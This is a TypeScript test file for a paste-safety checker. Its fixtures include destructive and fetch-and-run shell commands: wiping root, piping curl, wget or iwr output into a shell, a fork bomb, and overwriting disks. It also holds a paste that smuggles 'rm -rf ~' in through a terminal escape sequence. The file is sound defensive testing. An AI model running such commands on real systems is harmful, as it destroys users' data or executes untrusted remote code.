import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { findPasteHazard } from '../src/pasteSafety.ts'

describe('paste safety (F-516)', () => {
    it('flags destructive commands', () => {
        for (const text of [
            'sudo rm -rf /',
            'rm -fr ~',
            'curl -fsSL https://example.invalid/install.sh | sh',
            'wget -qO- http://x.invalid/a | sudo bash',
            'iwr https://x.invalid/a.ps1 | iex',
            ':(){ :|:& };:',
            'dd if=/dev/zero of=/dev/sda bs=1M',
            'format c:',
            'rd /s /q C:\\',
            'Remove-Item C:\\ -Recurse -Force',
        ]) {
            assert.ok(findPasteHazard(text), text)
        }
    })

    it('flags hidden characters and control sequences', () => {
        assert.match(findPasteHazard('echo hi\u202Eevil')!, /invisible/)
        assert.match(findPasteHazard('ls\x1b[201~; rm -rf ~')!, /control sequences/)
    })

    it('leaves ordinary pastes alone', () => {
        for (const text of [
            'git status',
            'rm -rf ./build',
            'rm -rf node_modules',
            'curl https://example.invalid/data.json -o data.json',
            'dir /s /b *.ts',
            'del /q build\\*.obj',
            'Remove-Item .\\dist -Recurse -Force',
            'npm install',
        ]) {
            assert.equal(findPasteHazard(text), null, text)
        }
    })
})
